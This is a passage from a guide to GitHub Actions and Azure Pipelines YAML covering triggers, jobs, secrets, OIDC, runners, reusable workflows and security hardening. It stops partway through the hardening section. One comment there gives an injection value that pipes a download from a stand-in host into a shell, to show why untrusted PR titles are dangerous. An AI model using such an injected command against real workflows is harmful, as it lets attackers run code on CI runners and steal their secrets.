# GitHub Actions and Azure DevOps Pipelines: The Complete Workflow Guide

_Last checked against the official docs: 8 December 2026._

This guide teaches you to write, secure, reuse and debug CI/CD automation on both platforms:

- **GitHub Actions**: YAML files called *workflows*, stored in `.github/workflows/`.
- **Azure Pipelines** (the CI/CD service inside Azure DevOps): YAML files called *pipelines*, usually `azure-pipelines.yml`.

Both do the same job: react to an event, get a machine, run your steps, and report a result. The vocabulary and a few rules differ. Part 1 maps one onto the other, Part 2 covers GitHub Actions, Part 3 covers Azure Pipelines, and Part 4 puts them side by side with production patterns and checklists.

## Contents

- [Part 1. Shared concepts](#part-1-shared-concepts)
- [Part 2. GitHub Actions](#part-2-github-actions)
  - [2.1 Anatomy of a workflow](#21-anatomy-of-a-workflow)
  - [2.2 Triggers](#22-triggers)
  - [2.3 Jobs](#23-jobs)
  - [2.4 Steps](#24-steps)
  - [2.5 Contexts, expressions and variables](#25-contexts-expressions-and-variables)
  - [2.6 Passing data: outputs, artifacts, caches](#26-passing-data-outputs-artifacts-caches)
  - [2.7 Secrets, permissions, OIDC and environments](#27-secrets-permissions-oidc-and-environments)
  - [2.8 Runners, containers and services](#28-runners-containers-and-services)
  - [2.9 Reuse: composite actions, reusable workflows, custom actions](#29-reuse-composite-actions-reusable-workflows-custom-actions)
  - [2.10 Security hardening](#210-security-hardening)
  - [2.11 Debugging](#211-debugging)
- [Part 3. Azure Pipelines](#part-3-azure-pipelines)
  - [3.1 Anatomy of a pipeline](#31-anatomy-of-a-pipeline)
  - [3.2 Triggers](#32-triggers)
  - [3.3 Stages, jobs and deployment jobs](#33-stages-jobs-and-deployment-jobs)
  - [3.4 Steps and tasks](#34-steps-and-tasks)
  - [3.5 Variables, parameters and expressions](#35-variables-parameters-and-expressions)
  - [3.6 Templates, extends and resources](#36-templates-extends-and-resources)
  - [3.7 Service connections, environments, approvals and secrets](#37-service-connections-environments-approvals-and-secrets)
  - [3.8 Agents, pools and containers](#38-agents-pools-and-containers)
  - [3.9 Artifacts, caching and test results](#39-artifacts-caching-and-test-results)
  - [3.10 Security hardening](#310-security-hardening)
  - [3.11 Debugging](#311-debugging)
- [Part 4. Side by side](#part-4-side-by-side)
  - [4.1 The same pipeline in both systems](#41-the-same-pipeline-in-both-systems)
  - [4.2 Feature comparison](#42-feature-comparison)
  - [4.3 Migrating between them](#43-migrating-between-them)
  - [4.4 Production patterns](#44-production-patterns)
  - [4.5 Checklists](#45-checklists)
- [Versions used in this guide](#versions-used-in-this-guide)
- [Sources](#sources)

---

# Part 1. Shared concepts

Every CI/CD run on either platform follows the same path:

```mermaid
flowchart LR
    A[Event<br/>push, PR, schedule, manual] --> B[Run is queued]
    B --> C[Machine is assigned<br/>runner / agent]
    C --> D[Code is checked out]
    D --> E[Steps run in order]
    E --> F{All steps pass?}
    F -- yes --> G[Artifacts published,<br/>next job or stage starts]
    F -- no --> H[Run fails,<br/>author is notified]
```

## Terminology map

| Concept | GitHub Actions | Azure Pipelines |
| --- | --- | --- |
| The YAML definition | Workflow | Pipeline |
| Where it lives | `.github/workflows/*.yml` (auto-discovered) | Any path, usually `azure-pipelines.yml` (you register it once in the UI) |
| One execution | Workflow run | Pipeline run (build) |
| Top-level grouping | none (jobs only) | Stage |
| Unit that gets a machine | Job | Job |
| Smallest unit | Step | Step |
| Packaged, reusable step | Action (`uses:`) | Task (`task:`) |
| The machine | Runner | Agent |
| Group of machines | Runner group / labels | Agent pool / demands |
| Hosted machine selector | `runs-on: ubuntu-latest` | `pool: { vmImage: ubuntu-latest }` |
| Reusable pipeline fragment | Reusable workflow, composite action | Template (`template:`, `extends:`) |
| Plain configuration value | Variable (`vars.X`), `env` | Variable (`$(X)`), variable group |
| Secret | Secret (`secrets.X`) | Secret variable, Key Vault-linked variable group |
| Deployment target with gates | Environment | Environment |
| Cloud credential | OIDC federation, secrets | Service connection (workload identity federation) |
| Build output passed on | Artifact | Pipeline artifact |
| Dependency cache | `actions/cache` | `Cache@2` |
| Run several variants | `strategy.matrix` | `strategy.matrix` |
| Marketplace | GitHub Marketplace | Visual Studio Marketplace (extensions) |

## YAML you need for both

- Indentation is spaces, never tabs. Two spaces per level is the convention.
- `key: value` is a mapping, `- item` is a list entry.
- `|` keeps line breaks in a multi-line string (use it for scripts). `>` folds them into spaces.
- Quote strings that YAML could misread: `'on'`, `'yes'`, `'1.10'`, anything starting with `*`, `{`, `[`, `@` or containing `: `.
- GitHub Actions supports YAML anchors (`&name`) and aliases (`*name`) to repeat a block. Azure Pipelines does not; use templates there.

---

# Part 2. GitHub Actions

## 2.1 Anatomy of a workflow

A workflow is one YAML file in `.github/workflows/`. GitHub finds it automatically once it is on a branch.

```mermaid
flowchart TD
    W[Workflow file] --> T[on: triggers]
    W --> J1[Job A<br/>own runner]
    W --> J2[Job B<br/>own runner]
    J1 --> S1[Step: uses an action]
    J1 --> S2[Step: run a script]
    J2 --> S3[Steps...]
    J1 -. needs .-> J2
```

A first complete workflow:

```yaml
# .github/workflows/ci.yml
name: CI                                  # shown in the Actions tab
run-name: CI for ${{ github.ref_name }} by @${{ github.actor }}

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

permissions:
  contents: read                          # least privilege for GITHUB_TOKEN

concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: true                # a new push cancels the old run

jobs:
  test:
    name: Lint and test
    runs-on: ubuntu-latest
    timeout-minutes: 15
    steps:
      - name: Check out code
        uses: actions/checkout@v7

      - name: Set up Node.js
        uses: actions/setup-node@v7
        with:
          node-version: 24
          cache: npm

      - name: Install dependencies
        run: npm ci

      - name: Lint
        run: npm run lint

      - name: Test
        run: npm test
```

### Top-level keys

| Key | Purpose |
| --- | --- |
| `name` | Display name of the workflow. |
| `run-name` | Display name of each run. Can use `github` and `inputs` contexts. |
| `on` | Events that start the workflow. Required. |
| `permissions` | Scopes granted to the automatic `GITHUB_TOKEN`. |
| `env` | Environment variables for every job. |
| `defaults` | Default `shell` and `working-directory` for `run` steps. |
| `concurrency` | Limits how many runs of a group execute at once. |
| `cache-mode` | Limits cache access for the workflow: `read`, `write`, `write-only`, `none`. |
| `jobs` | The work. Required. |

## 2.2 Triggers

### Common events

| Event | Fires when | Notes |
| --- | --- | --- |
| `push` | Commits or tags are pushed | Filter by `branches`, `tags`, `paths`. |
| `pull_request` | A PR is opened, updated, reopened | Runs on the merge commit. Fork PRs get a read-only token and no secrets. |
| `pull_request_target` | Same PR activity | Runs the workflow from the **base** branch with secrets. Dangerous with untrusted code. |
| `workflow_dispatch` | Someone clicks "Run workflow", or calls the API/CLI | Supports typed inputs. |
| `workflow_call` | Another workflow calls this one | Makes the file a reusable workflow. |
| `schedule` | A cron time is reached | Runs on the default branch only. |
| `workflow_run` | Another workflow is requested or completes | Used to chain workflows. |
| `repository_dispatch` | An external system calls the API | Custom `event_type` and `client_payload`. |
| `release` | A release is published, created, edited | Common for publishing packages. |
| `merge_group` | A PR enters the merge queue | Required if you use merge queues with required checks. |
| `issues`, `issue_comment`, `discussion` | Issue and comment activity | For triage and bots. |
| `deployment_status`, `registry_package`, `page_build` | Deployment, package and Pages events | Niche but useful. |

### Filters

```yaml
on:
  push:
    branches:
      - main
      - 'release/**'
    tags:
      - 'v*.*.*'
    paths:
      - 'src/**'
      - 'package*.json'
  pull_request:
    types: [opened, synchronize, reopened, ready_for_review]
    branches: [main]
    paths-ignore:
      - 'docs/**'
      - '**.md'
```

Rules to remember:

- You cannot use `branches` and `branches-ignore` on the same event. The same applies to `paths` / `paths-ignore` and `tags` / `tags-ignore`. Use a `!` pattern to exclude inside an include list: `- '!release/**-alpha'`.
- With both `branches` and `paths`, both must match.
- If a required status check is skipped because of a path filter, the PR stays blocked. Use a job-level `if` instead of a path filter for required checks, or add a lightweight always-run job.

### Manual runs with inputs

```yaml
on:
  workflow_dispatch:
    inputs:
      environment:
        description: Where to deploy
        type: environment          # dropdown of the repo's environments
        required: true
      log-level:
        type: choice
        options: [info, debug]
        default: info
      dry-run:
        type: boolean
        default: false
      version:
        type: string
```

Input types are `string`, `boolean`, `number`, `choice` and `environment`. Read them with `${{ inputs.dry-run }}`.

### Schedules

```yaml
on:
  schedule:
    - cron: '30 5 * * 1-5'            # 05:30, Monday to Friday
      timezone: 'Europe/Rome'         # IANA name; default is UTC
```

- The shortest interval is every 5 minutes.
- Scheduled runs use the workflow file on the default branch.
- Runs can start late when GitHub is busy. Avoid the top of the hour.
- In public repositories, schedules are paused after 60 days without repository activity.

### Chaining workflows

```yaml
on:
  workflow_run:
    workflows: [CI]
    types: [completed]
    branches: [main]

jobs:
  deploy:
    if: github.event.workflow_run.conclusion == 'success'
    runs-on: ubuntu-latest
    steps:
      - run: echo "CI passed on main"
```

Events created with the default `GITHUB_TOKEN` do not start new workflow runs, except `workflow_dispatch` and `repository_dispatch`. This prevents accidental loops. If a workflow must trigger another one by pushing, use a GitHub App token.

## 2.3 Jobs

Each job runs on its own fresh runner. Jobs run in parallel unless `needs` orders them.

```yaml
jobs:
  build:
    runs-on: ubuntu-latest
    steps: [ ... ]

  test:
    needs: build                       # waits for build
    runs-on: ubuntu-latest
    steps: [ ... ]

  deploy:
    needs: [build, test]               # waits for both
    if: github.ref == 'refs/heads/main'
    runs-on: ubuntu-latest
    steps: [ ... ]
```

### Job-level keys

| Key | Purpose |
| --- | --- |
| `name` | Display name. |
| `runs-on` | Runner label, list of labels, or `{ group, labels }`. |
| `needs` | Jobs that must finish first. |
| `if` | Condition for running the job. |
| `permissions` | Overrides workflow-level token permissions. |
| `environment` | Deployment environment (name, optional `url`, optional `deployment: false`). |
| `concurrency` | Job-level concurrency group. |
| `cache-mode` | Job-level cache access; overrides the workflow value. |
| `outputs` | Values exposed to dependent jobs. |
| `env` | Environment variables for all steps in the job. |
| `defaults` | Default shell and working directory. |
| `strategy` | Matrix, `fail-fast`, `max-parallel`. |
| `continue-on-error` | Let the workflow pass even if this job fails. |
| `timeout-minutes` | Kill the job after this many minutes. Default 360. |
| `container` | Run the steps inside a container image. |
| `services` | Sidecar containers such as databases. |
| `snapshot` | Build a custom runner image from the job (custom images feature). |
| `uses`, `with`, `secrets` | Call a reusable workflow instead of defining steps. |
| `steps` | The step list. |

### Matrix builds

```yaml
jobs:
  test:
    runs-on: ${{ matrix.os }}
    strategy:
      fail-fast: false                 # keep going when one variant fails
      max-parallel: 4
      matrix:
        os: [ubuntu-latest, windows-latest, macos-latest]
        node: [22, 24]
        include:
          - os: ubuntu-latest          # add a key to one combination
            node: 24
            coverage: true
        exclude:
          - os: macos-latest
            node: 22
    steps:
      - uses: actions/checkout@v7
      - uses: actions/setup-node@v7
        with:
          node-version: ${{ matrix.node }}
      - run: npm ci
      - run: npm test
      - if: matrix.coverage
        run: npm run coverage
```

- A matrix can generate at most 256 jobs per workflow run.
- `include` adds keys to matching combinations, or creates a new combination if nothing matches.
- A matrix can be computed at run time: have an earlier job output a JSON string and use `matrix: ${{ fromJSON(needs.plan.outputs.matrix) }}`.

### Conditions

`if` takes an expression. The `${{ }}` wrapper is optional in `if`.

```yaml
if: github.event_name == 'push' && startsWith(github.ref, 'refs/tags/v')
if: always()                                   # run even after failure or cancel
if: failure()                                  # run only if something before failed
if: cancelled()
if: success() && github.actor != 'dependabot[bot]'
if: always() && needs.build.result == 'success' # run even if a sibling was skipped
```

A job is skipped when any job in its `needs` chain failed or was skipped, unless its `if` uses a status function such as `always()`.

Do not put text outside `${{ }}` in an `if` (for example `if: ${{ a }} == 'x'`). The whole thing becomes a non-empty string, which is always true.

### Concurrency

```yaml
# Cancel superseded CI runs on the same branch
concurrency:
  group: ci-${{ github.ref }}
  cancel-in-progress: true
```

```yaml
# Never cancel a deployment; queue them all
concurrency:
  group: deploy-production
  queue: max
```

- By default (`queue: single`) only one run waits in a group; a newer waiting run replaces the older one.
- `queue: max` keeps up to 100 runs pending. It cannot be combined with `cancel-in-progress: true`.
- A useful mix: `cancel-in-progress: ${{ github.event_name == 'pull_request' }}`.

## 2.4 Steps

A step either runs an action (`uses`) or a script (`run`).

```yaml
steps:
  - name: Build
    id: build
    run: |
      npm run build
      echo "size=$(du -sk dist | cut -f1)" >> "$GITHUB_OUTPUT"
    working-directory: web
    shell: bash
    env:
      NODE_ENV: production
    timeout-minutes: 10
    continue-on-error: false

  - name: Use an action
    uses: actions/upload-artifact@v7
    with:
      name: web-dist
      path: web/dist
```

### Step keys

`id`, `name`, `if`, `uses`, `with`, `run`, `shell`, `working-directory`, `env`, `continue-on-error`, `timeout-minutes` (maximum 360), plus the concurrency keys below.

### How to reference an action

| Form | Meaning |
| --- | --- |
| `actions/checkout@v7` | Public action at a major tag. Convenient; the tag can move. |
| `actions/checkout@<40-char commit SHA>  # v7.0.1` | Pinned to an exact commit. The safest form. |
| `./.github/actions/setup` | Action in the same repository (check out first). |
| `my-org/my-repo/path/to/action@v1` | Action in a subfolder of another repository. |
| `docker://alpine:3.20` | Run a container image as the step. |

### Shells

The default shell is `bash` on Linux and macOS and `pwsh` on Windows. Other values: `sh`, `python`, `cmd`, `powershell`. Bash steps run with `set -eo pipefail`, so a failing command fails the step.

```yaml
defaults:
  run:
    shell: bash
    working-directory: app
```

### Running steps concurrently

Steps used to be strictly sequential. Four keywords now let steps overlap inside one job:

```yaml
steps:
  - uses: actions/checkout@v7
  - run: npm ci

  # Run three checks at once, then continue
  - parallel:
      - run: npm run lint
      - run: npm run typecheck
      - run: npm run test:unit

  # Start a server in the background, test against it, then stop it
  - id: api
    run: npm run start:api
    background: true

  - run: npm run test:e2e

  - cancel: api
```

| Keyword | What it does |
| --- | --- |
| `background: true` | Starts the step and immediately moves on. Give it an `id`. |
| `wait: api` or `wait: [a, b]` | Blocks until the named background steps finish; fails if one failed. |
| `wait-all:` | Blocks until every active background step finishes. |
| `cancel: api` | Stops a background step (SIGTERM, then SIGKILL). |
| `parallel:` | Runs a list of steps as background steps with an implicit wait at the end. |

Limits: at most 10 background steps run at once per job, outputs of a background step are readable only after a `wait`, and these keywords are not allowed inside composite actions.

## 2.5 Contexts, expressions and variables

### Contexts

A context is an object you read inside `${{ }}`.

| Context | Contains | Example |
| --- | --- | --- |
| `github` | Event, ref, SHA, actor, repository | `github.sha`, `github.event.pull_request.number` |
| `env` | Variables set with `env:` | `env.NODE_ENV` |
| `vars` | Configuration variables from settings | `vars.AZURE_CLIENT_ID` |
| `secrets` | Secrets | `secrets.NPM_TOKEN` |
| `inputs` | `workflow_dispatch` / `workflow_call` inputs | `inputs.environment` |
| `matrix` | Current matrix combination | `matrix.os` |
| `strategy` | `fail-fast`, `job-index`, `job-total` | `strategy.job-index` |
| `steps` | Outputs and result of earlier steps | `steps.build.outputs.size` |
| `needs` | Outputs and result of jobs in `needs` | `needs.build.outputs.tag` |
| `job` | Current job status, container and service info | `job.status` |
| `jobs` | Job outputs, only in reusable workflows | `jobs.build.outputs.tag` |
| `runner` | OS, arch, temp dir | `runner.os`, `runner.temp` |

### Operators and functions

Operators: `==`, `!=`, `<`, `<=`, `>`, `>=`, `&&`, `||`, `!`, `( )`, `[ ]`, `.`. String comparison ignores case.

| Function | Use |
| --- | --- |
| `contains(search, item)` | Substring or array membership. |
| `startsWith(s, v)`, `endsWith(s, v)` | Prefix and suffix tests. |
| `format('{0}-{1}', a, b)` | String formatting. |
| `join(array, ', ')` | Join array values. |
| `toJSON(value)`, `fromJSON(string)` | Convert to and from JSON. `fromJSON` also turns `'true'` into a boolean. |
| `hashFiles('**/package-lock.json')` | SHA-256 over matching files; used for cache keys. |
| `case(pred1, val1, pred2, val2, ..., default)` | Real if / else-if / else. |
| `success()`, `failure()`, `cancelled()`, `always()` | Status checks for `if`. |

```yaml
env:
  DEPLOY_ENV: |-
    ${{ case(
      github.ref == 'refs/heads/main', 'production',
      github.ref == 'refs/heads/staging', 'staging',
      'development'
    ) }}
```

Before `case` existed, people wrote `cond && 'a' || 'b'`. That breaks when `'a'` is falsy (empty string, `0`, `false`). Prefer `case`.

### Three kinds of variables

```yaml
env:                                   # 1. env: workflow, job or step scope
  REGISTRY: ghcr.io

jobs:
  build:
    runs-on: ubuntu-latest
    steps:
      - run: echo "$REGISTRY"                         # shell reads the env var
      - run: echo "${{ vars.TEAM_NAME }}"             # 2. configuration variable
      - run: echo "$GITHUB_SHA on $RUNNER_OS"         # 3. default variables
```

Configuration variables (`vars`) are created in **Settings → Secrets and variables → Actions → Variables** at organization, repository or environment level. The most specific level wins.

Useful default variables: `GITHUB_SHA`, `GITHUB_REF`, `GITHUB_REF_NAME`, `GITHUB_REPOSITORY`, `GITHUB_WORKSPACE`, `GITHUB_RUN_ID`, `GITHUB_RUN_NUMBER`, `GITHUB_RUN_ATTEMPT`, `GITHUB_ACTOR`, `GITHUB_EVENT_NAME`, `GITHUB_EVENT_PATH`, `RUNNER_OS`, `RUNNER_ARCH`, `RUNNER_TEMP`.

`${{ }}` is replaced by GitHub **before** the script runs. `$VAR` is read by the shell **while** it runs. This difference matters for security (see 2.10).

### Workflow commands

Scripts talk to the runner by writing to special files or printing special lines.

```bash
echo "tag=v1.2.3"        >> "$GITHUB_OUTPUT"        # step output
echo "APP_ENV=staging"   >> "$GITHUB_ENV"           # env var for later steps
echo "$HOME/.local/bin"  >> "$GITHUB_PATH"          # add to PATH for later steps
echo "### Build passed"  >> "$GITHUB_STEP_SUMMARY"  # Markdown on the run page

echo "::add-mask::$TOKEN"                           # hide a value in logs
echo "::notice file=app.js,line=10::Check this"     # annotation
echo "::warning::Deprecated flag"
echo "::error::Build failed"
echo "::group::Install logs"; npm ci; echo "::endgroup::"
```

Multi-line output values use a delimiter:

```bash
{
  echo "notes<<EOF"
  cat CHANGELOG.md
  echo "EOF"
} >> "$GITHUB_OUTPUT"
```

## 2.6 Passing data: outputs, artifacts, caches

Jobs do not share a filesystem. Pick the mechanism by what you need to pass.

| Need | Use |
| --- | --- |
| A small string between steps | Step output (`$GITHUB_OUTPUT`) or `$GITHUB_ENV` |
| A small string between jobs | Job `outputs` + `needs` |
| Files between jobs, or files to keep | Artifacts |
| Dependencies reused across runs | Cache |

### Outputs between jobs

```yaml
jobs:
  version:
    runs-on: ubuntu-latest
    outputs:
      tag: ${{ steps.calc.outputs.tag }}
    steps:
      - id: calc
        run: echo "tag=1.4.${{ github.run_number }}" >> "$GITHUB_OUTPUT"

  build:
    needs: version
    runs-on: ubuntu-latest
    steps:
      - run: echo "Building ${{ needs.version.outputs.tag }}"
```

Outputs are strings. GitHub drops an output that looks like it contains a secret.

### Artifacts

```yaml
  build:
    runs-on: ubuntu-latest
    steps:
      - uses: actions/checkout@v7
      - run: npm ci && npm run build
      - uses: actions/upload-artifact@v7
        with:
          name: dist
          path: dist/
          retention-days: 7
          if-no-files-found: error

  deploy:
    needs: build
    runs-on: ubuntu-latest
    steps:
      - uses: actions/download-artifact@v8
        with:
          name: dist
          path: dist/
```

- Artifact names must be unique within a run. In a matrix, include the matrix values in the name.
- Artifacts are immutable once uploaded.
- Default retention is 90 days; lower it to save storage.
- Hidden files are excluded unless you opt in.

### Caches

```yaml
- uses: actions/cache@v5
  id: cache
  with:
    path: ~/.npm
    key: npm-${{ runner.os }}-${{ hashFiles('**/package-lock.json') }}
    restore-keys: |
      npm-${{ runner.os }}-

- if: steps.cache.outputs.cache-hit != 'true'
  run: echo "Cache miss, running a full install"
```

- `key` must match exactly for a hit. `restore-keys` are prefixes tried in order as a fallback.
- A cache is readable from its own branch and from the default branch. A PR can read the base branch's caches but not other PRs' caches.
- Caches not read for 7 days are evicted. Repositories get a storage allowance (10 GB by default); the oldest caches are evicted beyond it.
- Most `setup-*` actions cache for you (`cache: npm`), which is simpler than `actions/cache`.
- `cache-mode` (workflow or job level) restricts access: `read`, `write`, `write-only`, `none`. If you omit it, GitHub picks `read` or `write` from the trigger type. Do not force `write` on workflows triggered by untrusted code; that reopens cache poisoning.

## 2.7 Secrets, permissions, OIDC and environments

### Secrets

Create them in **Settings → Secrets and variables → Actions** at organization, repository or environment level.

```yaml
steps:
  - run: npm publish
    env:
      NODE_AUTH_TOKEN: ${{ secrets.NPM_TOKEN }}
```

- Secrets are masked in logs, but only exact matches. A base64-encoded or split secret is not masked.
- Secrets are not passed to workflows triggered by pull requests from forks.
- Secrets cannot be used directly in `if`. Copy to `env` first and test the env value.
- Pass secrets through `env`, not as command-line arguments (arguments show up in process lists).

### GITHUB_TOKEN permissions

Every job gets an automatic token, `secrets.GITHUB_TOKEN`, that expires when the job ends. Declare what it may do:

```yaml
permissions:
  contents: read            # workflow-level default

jobs:
  release:
    permissions:            # job-level override
      contents: write       # create a release
      packages: write       # push to GHCR
      id-token: write       # request an OIDC token
```

Available scopes: `actions`, `artifact-metadata`, `attestations`, `checks`, `code-quality`, `contents`, `deployments`, `discussions`, `id-token`, `issues`, `packages`, `pages`, `pull-requests`, `security-events`, `statuses`, `vulnerability-alerts`. Values are `read`, `write` or `none`. Once you list any scope, every unlisted scope becomes `none`. `permissions: {}` grants nothing.

### OIDC: cloud access without stored secrets

Instead of storing a cloud key as a secret, the job asks GitHub for a short-lived signed token and the cloud provider exchanges it for credentials. Nothing long-lived exists to leak.

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: production
    permissions:
      id-token: write
      contents: read
    steps:
      - uses: actions/checkout@v7

      # Azure: federated credential on an Entra app registration or managed identity
      - uses: azure/login@<commit-sha>            # pin to a release
        with:
          client-id: ${{ vars.AZURE_CLIENT_ID }}
          tenant-id: ${{ vars.AZURE_TENANT_ID }}
          subscription-id: ${{ vars.AZURE_SUBSCRIPTION_ID }}

      - run: az webapp list --output table
```

For AWS the equivalent is `aws-actions/configure-aws-credentials` with `role-to-assume`; for Google Cloud, `google-github-actions/auth` with a workload identity provider.

On the cloud side, restrict the trust to a specific subject, for example `repo:my-org/my-repo:environment:production`. A trust rule that accepts any branch of any repository in your organization is too wide.

### Environments

An environment is a named target (`staging`, `production`) with its own secrets, variables and protection rules. Configure it in **Settings → Environments**.

```yaml
jobs:
  deploy:
    runs-on: ubuntu-latest
    environment:
      name: production
      url: https://app.example.com
    steps:
      - run: ./deploy.sh
        env:
          API_KEY: ${{ secrets.API_KEY }}   # environment-scoped secret
```

Protection rules:

- **Required reviewers**: the job pauses until someone approves.
- **Wait timer**: a delay before the job starts.
- **Deployment branches and tags**: only listed refs may deploy.
- **Custom rules**: GitHub Apps that gate deployments.

A job gets an environment's secrets only after its protection rules pass.

To read an environment's secrets and variables without recording a deployment (for example in a test job):

```yaml
environment:
  name: testing
  deployment: false
```

This is not compatible with custom deployment protection rules.

## 2.8 Runners, containers and services

### GitHub-hosted runners

Each job gets a fresh VM that is destroyed afterwards.

| OS | Labels | Public repos | Private repos |
| --- | --- | --- | --- |
| Linux x64 | `ubuntu-latest`, `ubuntu-24.04`, `ubuntu-22.04`, `ubuntu-26.04` | 4 CPU, 16 GB | 2 CPU, 8 GB |
| Linux x64, small | `ubuntu-slim` | 1 CPU, 5 GB | 1 CPU, 5 GB |
| Linux arm64 | `ubuntu-24.04-arm`, `ubuntu-22.04-arm`, `ubuntu-26.04-arm` | 4 CPU, 16 GB | 2 CPU, 8 GB |
| Windows x64 | `windows-latest`, `windows-2025`, `windows-2022` (`windows-2025-vs2026` on public repos) | 4 CPU, 16 GB | 2 CPU, 8 GB |
| Windows arm64 | `windows-11-arm`, `windows-11-vs2026-arm` | 4 CPU, 16 GB | 2 CPU, 8 GB |
| macOS arm64 | `macos-latest`, `macos-14`, `macos-15`, `macos-26`, `xcode-27` | 3 CPU, 7 GB | 3 CPU, 7 GB |
| macOS Intel | `macos-15-intel`, `macos-26-intel` | 4 CPU, 14 GB | 4 CPU, 14 GB |

- All standard runners have 14 GB of SSD storage.
- `-latest` labels move to a newer OS over time. Pin a version (`ubuntu-24.04`) when you need stability.
- `ubuntu-slim` is a cheaper option for light jobs such as labelling or notifications.
- Standard runners are free for public repositories. Private repositories consume your plan's included minutes, then per-minute rates. Hosted runner prices were cut by up to 39% on 1 January 2026; a proposed per-minute charge for self-hosted runners was postponed.
- **Larger runners** (more cores, GPUs, static IPs) are available on paid plans; you select them by the label or runner group you define.

### Limits worth knowing

| Limit | Value |
| --- | --- |
| Job run time on hosted runners | 6 hours |
| Workflow run time | 35 days |
| Matrix size | 256 jobs per run |
| Reusable workflow nesting | 10 levels, 50 workflows per run |
| Background steps | 10 at once per job |

### Self-hosted runners

Use them for private network access, special hardware, or cost at very high volume.

```yaml
runs-on: [self-hosted, linux, x64, gpu]     # all labels must match

runs-on:
  group: build-farm                          # runner group
  labels: [linux, x64]
```

- Prefer **ephemeral** runners (one job, then replaced). A long-lived runner keeps files, credentials and processes between jobs.
- For Kubernetes, Actions Runner Controller (ARC) scales ephemeral runners with demand.
- Never attach self-hosted runners to a public repository: anyone who opens a PR could run code on your machine.
- Use runner groups to control which repositories may use which runners.

### Container jobs

```yaml
jobs:
  test:
    runs-on: ubuntu-latest
    container:
      image: node:24-bookworm
      credentials:
        username: ${{ github.actor }}
        password: ${{ secrets.GITHUB_TOKEN }}
      env:
        CI: true
      options: --cpus 2
    steps:
      - uses: actions/checkout@v7
      - run: node --version
```

Container jobs and services need a Linux runner.

### Service containers

```yaml
jobs:
  integration:
    runs-on: ubuntu-latest
    services:
      postgres:
        image: postgres:17
        env:
          POSTGRES_PASSWORD: postgres
        ports:
          - 5432:5432
        options: >-
          --health-cmd pg_isready
          --health-interval 10s
          --health-timeout 5s
          --health-retries 5
    steps:
      - uses: actions/checkout@v7
      - run: npm ci && npm run test:integration
        env:
          DATABASE_URL: postgres://postgres:postgres@localhost:5432/postgres
```

When the job itself runs in a container, reach the service by its name (`postgres:5432`) instead of `localhost`. Recent releases also let you override a service container's entrypoint and command.

## 2.9 Reuse: composite actions, reusable workflows, custom actions

| You want to reuse | Use | Called at |
| --- | --- | --- |
| A few steps | Composite action | Step level (`uses:` in `steps`) |
| Whole jobs, with their runners and environments | Reusable workflow | Job level (`uses:` in `jobs`) |
| Logic best written in code | JavaScript or Docker action | Step level |
| A repeated YAML block in one file | YAML anchor | Same file |
| A starting point for new repos | Workflow template | Copied when creating a workflow |

### Composite action

```yaml
# .github/actions/setup-app/action.yml
name: Set up app
description: Install Node and dependencies
inputs:
  node-version:
    description: Node.js version
    default: '24'
outputs:
  cache-hit:
    description: Whether the npm cache was restored
    value: ${{ steps.node.outputs.cache-hit }}
runs:
  using: composite
  steps:
    - id: node
      uses: actions/setup-node@v7
      with:
        node-version: ${{ inputs.node-version }}
        cache: npm
    - run: npm ci
      shell: bash                      # shell is required on every run step
```

```yaml
# In a workflow
steps:
  - uses: actions/checkout@v7          # needed before a local action
  - uses: ./.github/actions/setup-app
    with:
      node-version: 24
```

Composite actions cannot read `secrets` directly; pass what they need as inputs.

### Reusable workflow

```yaml
# .github/workflows/deploy.yml
name: Deploy
on:
  workflow_call:
    inputs:
      environment:
        type: string
        required: true
    secrets:
      deploy-token:
        required: true
    outputs:
      url:
        description: Deployed URL
        value: ${{ jobs.deploy.outputs.url }}

jobs:
  deploy:
    runs-on: ubuntu-latest
    environment: ${{ inputs.environment }}
    outputs:
      url: ${{ steps.go.outputs.url }}
    steps:
      - uses: actions/checkout@v7
      - id: go
        run: ./deploy.sh "${{ inputs.environment }}"
        env:
          TOKEN: ${{ secrets.deploy-token }}
```

```yaml
# Caller
jobs:
  staging:
    uses: ./.github/workflows/deploy.yml               # same repo
    with:
      environment: staging
    secrets:
      deploy-token: ${{ secrets.STAGING_TOKEN }}

  production:
    needs: staging
    uses: my-org/platform/.github/workflows/deploy.yml@v2   # other repo
    with:
      environment: production
    secrets: inherit                                   # pass all caller secrets
```

- `workflow_call` input types are `string`, `number` and `boolean`.
- `secrets: inherit` works within the same organization or enterprise.
- You can nest up to 10 levels and call up to 50 workflows in one run.
- A job that calls a reusable workflow cannot also have `steps`.
- The caller's `env` is not passed down. Use inputs.

### JavaScript and Docker actions

```yaml
# action.yml for a JavaScript action
name: Greet
inputs:
  who: { description: Name, required: true }
runs:
  using: node24
  main: dist/index.js
```

```yaml
# action.yml for a Docker action
name: Scan
runs:
  using: docker
  image: Dockerfile
  args: ['--path', '${{ inputs.path }}']
```

JavaScript actions start fast and run on every OS; bundle dependencies into `dist/`. Docker actions carry their own tools but run only on Linux runners.

Release actions with semantic version tags (`v1.2.3`) and move a major tag (`v1`) forward for users who track the major.

### YAML anchors

```yaml
jobs:
  test:
    runs-on: ubuntu-latest
    steps:
      - &checkout
        uses: actions/checkout@v7
      - run: npm test
  lint:
    runs-on: ubuntu-latest
    steps:
      - *checkout
      - run: npm run lint
```

### Organization-wide sharing

- **Workflow templates**: put templates in the organization's `.github` repository under `workflow-templates/`. They appear when someone creates a new workflow.
- **Required workflows**: enforce a workflow on many repositories through organization rulesets.
- **Allowed actions policy**: restrict which actions and reusable workflows may run (organization or repository settings).

## 2.10 Security hardening

CI systems hold credentials and run code on every push, which makes them a prime target. Apply these in order of payoff.

**1. Least-privilege token.** Set `permissions: contents: read` at the top of every workflow and widen per job.

**2. Pin third-party actions to a full commit SHA.** A tag can be moved to malicious code; a SHA cannot.

```yaml
- uses: some-org/some-action@8f4b7f84864484a7bf31766abe9204da3cbe65b3   # v3.1.0
```

**3. Lock the whole dependency graph.** Workflow dependency lockfiles (generally available since 28 October 2026) record commit SHAs for direct and transitive action dependencies in `.github/workflows/actions.lock`. The runner executes the recorded commits even if a tag later moves. The `gh actions-lock` CLI extension creates, updates and verifies the file; Dependabot updates lockfile entries in its PRs; admins can enable a "Require lockfile" policy. A lockfile guarantees *which* code runs, not that the code is safe, so still review the update PRs.

**4. Never interpolate untrusted input into a script.**

```yaml
# VULNERABLE: a PR title like  "; curl evil.sh | sh; "  runs as code
- run: |
